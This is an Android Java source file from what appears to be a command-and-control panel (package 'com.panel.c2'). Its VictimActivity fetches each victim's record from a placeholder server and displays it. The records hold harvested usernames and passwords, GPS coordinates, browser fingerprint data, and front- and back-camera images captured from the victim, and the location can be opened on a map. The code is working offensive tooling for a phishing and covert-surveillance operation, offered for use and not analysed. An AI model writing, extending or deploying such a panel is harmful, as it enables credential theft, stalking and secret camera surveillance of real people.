package com.panel.c2;

import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class VictimActivity extends AppCompatActivity {
    private static final String SERVER = "https://your-server.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private String victimId;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_victim);

        victimId = getIntent().getStringExtra("id");
        if (victimId == null) { finish(); return; }

        findViewById(R.id.vMapBtn).setOnClickListener(v -> openMap());
        load();
    }

    private void load() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                ui.post(() -> render(v));
            } catch (Exception e) {
                ui.post(() -> ((TextView)findViewById(R.id.vTitle))
                        .setText("خطأ: " + e.getMessage()));
            }
        }).start();
    }

    private void render(JSONObject v) {
        try {
            ((TextView)findViewById(R.id.vTitle)).setText("ضحية " + v.getString("id"));

            long created = v.optLong("created", System.currentTimeMillis());
            ((TextView)findViewById(R.id.vTime)).setText(
                    new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault())
                            .format(new Date(created)));

            JSONArray creds = v.optJSONArray("creds");
            StringBuilder cb = new StringBuilder();
            if (creds != null && creds.length() > 0) {
                for (int i = 0; i < creds.length(); i++) {
                    JSONObject c = creds.getJSONObject(i);
                    cb.append("👤 ").append(c.optString("u", "-")).append("\n");
                    cb.append("🔑 ").append(c.optString("p", "-")).append("\n\n");
                }
            } else cb.append("لا توجد بيانات");
            ((TextView)findViewById(R.id.vCreds)).setText(cb.toString().trim());

            JSONObject loc = v.optJSONObject("location");
            TextView locView = findViewById(R.id.vLoc);
            Button mapBtn = findViewById(R.id.vMapBtn);
            if (loc != null) {
                locView.setText("lat: " + loc.optDouble("lat")
                        + "\nlon: " + loc.optDouble("lon")
                        + "\ndacc: " + loc.optDouble("acc", 0) + "m");
                mapBtn.setVisibility(Button.VISIBLE);
            } else {
                locView.setText("لا يوجد موقع");
                mapBtn.setVisibility(Button.GONE);
            }

            JSONArray meta = v.optJSONArray("meta");
            StringBuilder mb = new StringBuilder();
            if (meta != null && meta.length() > 0) {
                JSONObject m = meta.getJSONObject(meta.length() - 1);
                mb.append("UA: ").append(m.optString("ua", "-")).append("\n");
                mb.append("Lang: ").append(m.optString("lang", "-")).append("\n");
                mb.append("Screen: ").append(m.optString("screen", "-")).append("\n");
                mb.append("TZ: ").append(m.optString("tz", "-")).append("\n");
                mb.append("Platform: ").append(m.optString("platform", "-"));
            } else mb.append("لا توجد معلومات");
            ((TextView)findViewById(R.id.vMeta)).setText(mb.toString());

            JSONArray frames = v.optJSONArray("frames");
            String lastFront = null, lastBack = null;
            if (frames != null) {
                for (int i = frames.length() - 1; i >= 0; i--) {
                    JSONObject f = frames.getJSONObject(i);
                    String facing = f.optString("facing", "front");
                    if ("front".equals(facing) && lastFront == null) lastFront = f.getString("file");
                    if ("back".equals(facing) && lastBack == null) lastBack = f.getString("file");
                    if (lastFront != null && lastBack != null) break;
                }
            }
            if (lastFront != null) loadImage(lastFront, findViewById(R.id.frontImg));
            if (lastBack != null) loadImage(lastBack, findViewById(R.id.backImg));
        } catch (Exception e) { e.printStackTrace(); }
    }

    private void loadImage(String file, ImageView target) {
        new Thread(() -> {
            try {
                byte[] data = httpGetBytes(SERVER + "/frame/" + file);
                ui.post(() -> target.setImageBitmap(
                        BitmapFactory.decodeByteArray(data, 0, data.length)));
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }

    private void openMap() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victim/" + victimId);
                JSONObject v = new JSONObject(resp);
                JSONObject loc = v.optJSONObject("location");
                if (loc == null) return;
                double lat = loc.optDouble("lat");
                double lon = loc.optDouble("lon");
                ui.post(() -> {
                    Uri uri = Uri.parse("geo:" + lat + "," + lon + "?q=" + lat + "," + lon);
                    startActivity(new android.content.Intent(
                            android.content.Intent.ACTION_VIEW, uri));
                });
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        java.io.BufferedReader r = new java.io.BufferedReader(
                new java.io.InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    private byte[] httpGetBytes(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        InputStream in = c.getInputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) > 0) b.write(buf, 0, n);
        in.close();
        return b.toByteArray();
    }
}